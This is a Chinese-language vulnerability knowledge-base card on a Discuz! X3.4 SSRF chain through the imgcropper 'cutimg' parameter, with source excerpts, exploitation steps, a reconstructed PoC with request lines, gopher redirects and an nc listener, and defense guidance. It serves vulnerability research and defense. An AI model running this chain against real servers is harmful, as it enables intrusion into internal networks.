---
id: web-generic-ssrf-discuz-x34-imgcropper-cutimg-dfsockopen-loopback-referer-ssrf
title: 'Discuz! X3.4 前台 imgcropper 的 cutimg 协议相对 URL 进 dfsockopen：scheme 为空被 curl 拼成 http://:// 落到 127.0.0.1:80，再借 logout referer 301 跳转与 #@ 解析差异打成任意地址 SSRF'
type: scenario
domain: web
path: web/generic/ssrf
technique: discuz-imgcropper-cutimg-protocol-relative-dfsockopen-loopback-redirect-ssrf
tags:
- web
- ssrf
- php
- discuz
- parse-url
- parser-differential
- loopback
- open-redirect
- curl
- gopher
cve: []
affected_versions: Discuz! X3.4
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:55:32+08:00'
  notes: '已对照原文及外链截图 r01-r07 核对：misc_imgcropper.php:55 的 $prefix.$_GET[''cutimg''] 拼接、class_image init 对 parse_url isset host 后 dfsockopen、function_filesock.php 的 scheme.''://''.host.port.path 与 CURLOPT_FOLLOWLOCATION、协议相对 URL（r01 var_dump(parse_url(''//google.com/''))、r02 url.c relative-scheme 分支）、http://:// 落 127.0.0.1:80、PHP 5.4 与 5.4 后需端口、logout referer 301（r04 location: http://localhost#@www.baidu.com，Server Apache/2.4.23 (Win32) PHP/5.4.45）、流程 bbs.test.com→127.0.0.1:80→evil.com→gopher（r05）、formhash 首页 hidden（r06）、脚本输出 /a/../ 与 nc 收到 hello_l3m0n（r07）均一致；affected_versions Discuz! X3.4 与原文标题/补丁 41eb5bb0 对应，保留。dedup：同文另一卡为第二跳 referer 校验绕过原子，与本卡完整链互补并列（likely_duplicate 不删）；其余候选 related。'
url: /docs/web/generic/ssrf/web-generic-ssrf-discuz-x34-imgcropper-cutimg-dfsockopen-loopback-referer-ssrf/
draft: false
kb_aliases:
- Discuz X3.4 前台 SSRF
- Discuz imgcropper SSRF
- cutimg SSRF
- 图片裁剪 SSRF
- dfsockopen 协议相对 URL
- 协议相对 URL 回环 SSRF
- Discuz 前台 SSRF
---

## 一句话结论

Discuz! X3.4 前台 `misc.php?mod=imgcropper` 把可控的 `cutimg` 直接拼在附件 URL 前缀（默认 `/`）后传给 `class_image::init()`；`parse_url()` 对 `//host/...` 协议相对 URL 也能解析出 host，于是进入 `dfsockopen()` 发起 curl。由于该 URL 没有 scheme，`dfsockopen()` 拼出的 `scheme.'://'.host.port.path` 变成 `http://://<host>...`，在原文环境（PHP 5.4.45 + 旧版 libcurl）实际请求 `http://127.0.0.1:80/<host>/<path>`，只能先打本机 80。若本机 80 也是 Discuz，就借 `member.php?mod=logging&action=logout` 的 referer 301 跳转（并用 `http://<HTTP_HOST>#@<target>` 的 parse_url/curl 解析差异绕过 referer 主机校验）跳到攻击者服务器，再由攻击者 302 到 `gopher://` 等任意协议与地址，形成完整可跨协议 SSRF。

## 原理

1. **入口拼接**（`source/module/misc/misc_imgcropper.php:55`）：
```php
$prefix = $_GET['picflag'] == 2 ? $_G['setting']['ftp']['attachurl'] : $_G['setting']['attachurl'];
if(!$image->Thumb($prefix.$_GET['cutimg'], $cropfile, $picwidth, $picheight)) {
```
`$prefix` 是附件 URL 配置（原文称默认 `/`），`$_GET['cutimg']` 完全可控。`cutimg` 传 `/<host>/...` 时，拼进 `Thumb()` 的 `$source` 是 `//<host>/...`，即协议相对 URL。

2. **parse_url 认出 host 即进 dfsockopen**（`source/class/class_image.php`，`init()` 52 行起、118 行）：
```php
$parse = parse_url($source);
if(isset($parse['host'])) {
    if(empty($target)) return -2;
    $data = dfsockopen($source);
    ...
```
PHP 5.4 的 `ext/standard/url.c` 有 relative-scheme URL 分支（`else if (*s == '/' && *(s+1) == '/') { s += 2; }`）；`var_dump(parse_url("//google.com/"))` 返回 `host=google.com`、`path=/`，所以协议相对 URL 能通过 `isset($parse['host'])`。原文说明相对 URL 解析自 PHP 5.4 起才有处理，要求 PHP > 5.3。

3. **dfsockopen 的 scheme 为空**（`source/function/function_filesock.php:14`）：
```php
$matches = parse_url($url);
$scheme = $matches['scheme'];
$host = $matches['host'];
$path = $matches['path'] ? $matches['path'].($matches['query'] ? '?'.$matches['query'] : '') : '/';
curl_setopt($ch, CURLOPT_URL, $scheme.'://'.($ip ? $ip : $host).($port ? ':'.$port : '').$path);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
```
协议相对 URL 的 `$scheme` 为 null，拼出的 curl URL 是 `://<host>:<port><path>`；curl 视作 `http://://<host>:<port><path>`，可控 host 反而落入 path 段，实际请求 `http://127.0.0.1:80/<host>/<path>`（原文实测结论；复检时现代 libcurl 8.6 会直接报 “No host present” 拒绝，说明利用依赖旧版 libcurl 与原文环境）。

4. **只能先打本机，需要第二跳**：第一跳落在 127.0.0.1:80，原文明确指出“由于 payload 构造中有第二次跳转，所以要求对方服务器的 127.0.0.1:80 也是 dz”。本机 80 上的 Discuz 自身提供一个可 GET、免登录、任意地址的 301 跳转：`member.php?mod=logging&action=logout` 读取 referer，经 `dreferer()`（`source/function/function_core.php:1498`）处理后由 `dshowmessage()` 发 `301 Location`。

5. **referer 主机校验绕过**：`dreferer()` 用 `parse_url($_G['referer'])` 取 host，要求等于 `$_SERVER['HTTP_HOST']` 或 `www.` 形式（或站点配置的 app 域名），否则回退默认页。把 referer 设为 `http://<HTTP_HOST>#@<target>/`：
   - `parse_url` 视角：`#` 开始 fragment，host 就是 `<HTTP_HOST>`，通过校验；
   - curl 跟随 301 视角：`#` 被当作 userinfo 的一部分、`@` 之后才是 host，实际连接 `<target>`（原文实测）。
   原文验证：`referer=http://localhost%23%40www.baidu.com` 时 301 响应 `location: http://localhost#@www.baidu.com`，进入 curl 后访问的是 `www.baidu.com`。

6. **跨协议**：`CURLOPT_FOLLOWLOCATION=true` 允许继续跟跳，第二跳到达攻击者服务器后返回 `302 Location: gopher://...` 即可打任意地址的任意协议（原文流程图：bbs.test.com → 127.0.0.1:80 → evil.com → gopher → any address）。

## 触发条件

- 目标为 Discuz! X3.4（修复前；官方仓库 DiscuzX 提交 41eb5bb0 为补丁），前台可访问 `misc.php?mod=imgcropper`（`misc_imgcropper.php`），可提交 `cutimg`、`picflag` 与 formhash。
- PHP > 5.3，且 `parse_url` 能把协议相对 URL 解析出 host（PHP 5.4 与之后的 payload 形态不同，见利用步骤）。
- 服务端 PHP/libcurl 为旧版本（原文测试环境 Apache/2.4.23 (Win32) PHP/5.4.45），会把 `http://://...` 落到 127.0.0.1:80；新版 libcurl 拒绝空 host。
- 目标 127.0.0.1:80 上也是 Discuz（提供 logout 的 referer 301 跳转）——原文明确的限制条件。
- 攻击者有一台可被服务端访问的 HTTP 主机，用于接住 301 后 302 到 gopher 等其它协议。
- 一个前台 formhash（首页 HTML 中即含 hidden 字段）。

## 利用步骤

1. 取 formhash：Discuz 首页源码中有 `<input type="hidden" name="formhash" value="...">`；原文另提到也可从 `home.php?mod=spacecp&ac=pm` 页面获取。
2. 构造 `cutimg`：以 `/` 开头（与默认 `$prefix=/` 拼成 `//...` 的协议相对 URL），按 PHP 版本决定是否带端口：
   - PHP 5.4：`//<host>/../<path>` 可正常解析；原文脚本输出的 payload 路径带 `/a/../` 段，形如 `redirect url: /a/../code-src/.../member.php%3fmod%3dlogging%26action%3dlogout%26referer%3dhttp%3a//a%2523%25401...%26quickforward%3d1`；
   - PHP 5.4 之后：需要端口，`//<host>:80/../<path>`；
   - 原文另提示“php 为 5.4 的时候，需要去掉 www.baidu.com 的端口号”。
3. 第一跳打本机 Discuz：让 `cutimg` 的 path 指向 `<Discuz 路径>/member.php?mod=logging&action=logout&referer=http://<HTTP_HOST>%23%40<attacker>&quickforward=1`。拼出的 curl URL 落到 `http://127.0.0.1:80/...`，即本机 Discuz。
4. 本机 Discuz `dreferer()` 解析 referer：`http://<HTTP_HOST>#@<attacker>` 的 host 等于当前 `HTTP_HOST` 而放行；`dshowmessage()` 返回 `301 Moved Permanently`，`Location: http://<HTTP_HOST>#@<attacker>`（原文截图为 `location: http://localhost#@www.baidu.com`）。
5. 服务端 curl 跟随该 Location：按上文解析差异实际连到 `<attacker>`。
6. 攻击者服务器返回 `302 Location: gopher://127.0.0.1:<port>/_<payload>`，curl 继续跟随，跨协议打内网任意地址（原文实测 `nc -l 52222` 收到 `hello_l3m0n`）。
7. 把 gopher 目标换成内网服务（Redis/FastCGI 等）做后续利用（原文未展开）。

## PoC

原文未逐字给出完整 HTTP 请求（只给了源码、301 截图、脚本运行输出），以下为依据原文参数名与截图重构的最小骨架，未执行：

```text
# 1) 触发：前台 misc.php?mod=imgcropper，cutimg 值需 URL 编码
GET /misc.php?mod=imgcropper&picflag=1&formhash=<formhash>&cutimg=<urlencode(payload)> HTTP/1.1
Host: <target>

# payload 内部形态（以 / 开头，与默认 prefix 拼成 //...）：
# PHP 5.4（不带端口）：
#   /localhost/a/../<discuz_path>/member.php?mod=logging&action=logout
#     &referer=http://localhost%23%40<attacker>&quickforward=1
# PHP 5.4 之后（带 :80）：
#   /localhost:80/a/../<discuz_path>/member.php?mod=logging&action=logout
#     &referer=http://localhost%23%40<attacker>&quickforward=1

# 2) 本机 Discuz 的 301（原文 DevTools 截图）：
POST /<discuz_path>/member.php?mod=logging&action=logout&referer=http://localhost%23%40www.baidu.com&quickforward=1 HTTP/1.1
Host: localhost
Content-Length: 2
→ HTTP/1.1 301 Moved Permanently
  location: http://localhost#@www.baidu.com

# 3) 攻击者服务器接住后 302 到 gopher：
HTTP/1.1 302 Found
Location: gopher://127.0.0.1:52222/_hello...
# 攻击机监听 nc -l 52222 收到 hello_l3m0n
```

## 变体与关联

- 关联：`[[web-generic-ssrf-php-parse-url-null-host-curl-loopback-read]]`（单斜杠致 parse_url host=null 落入回环）、`[[web-generic-ssrf-php-parse-url-libcurl-multi-at-differential]]`（多 `@` userinfo 解析差异）同属 parse_url/curl 解析差异族；本卡新增“协议相对 URL → dfsockopen scheme 为空 → `http://://` 落 127.0.0.1:80”的原语与 `#@` fragment 形态。
- 关联：本链第二跳的 referer 校验绕过单独成卡：`[[web-generic-ssrf-discuz-dreferer-logout-referer-fragment-at-parse-url-curl-bypass]]`。
- 变体：`referer=http://<HTTP_HOST>%23%40<target>` 在 `Host: localhost`（原文 DevTools 示例）与 `Host: a`（原文脚本实测输出）两种 HTTP_HOST 下都成立；跨协议阶段由攻击者 302 的 Location 决定目标协议（gopher 等）。

## 检测与防御

- 升级到 DiscuzX 含提交 41eb5bb0 的版本（修复 misc_imgcropper/class_image 的 dfsockopen 路径）。
- 代码层：不要对用户可控拼接的 URL 直接 `parse_url` 后交给 `dfsockopen`；若必须远程抓图，校验 scheme 仅 http/https、host 白名单，并拒绝协议相对/无 scheme URL。
- 网络层：限制服务器出站访问 127.0.0.1 与内网；关闭 `CURLOPT_FOLLOWLOCATION` 或对每一跳 Location 重新校验 scheme/host。
- 检测：审计 `dfsockopen`/`curl_setopt` 在 `parse_url` 的 scheme 为空时的处理；关注 `misc.php?mod=imgcropper` 的 `cutimg` 含 `//`、`..`、`%23%40` 等特征；关注服务器向本机 80 发出的带异常 path/Host 的 HTTP 请求。
- referer 类校验：基于规范化 URL 的 authority 比对，拒绝 `#`、`@` 等歧义字符，且校验与执行使用同一解析器。
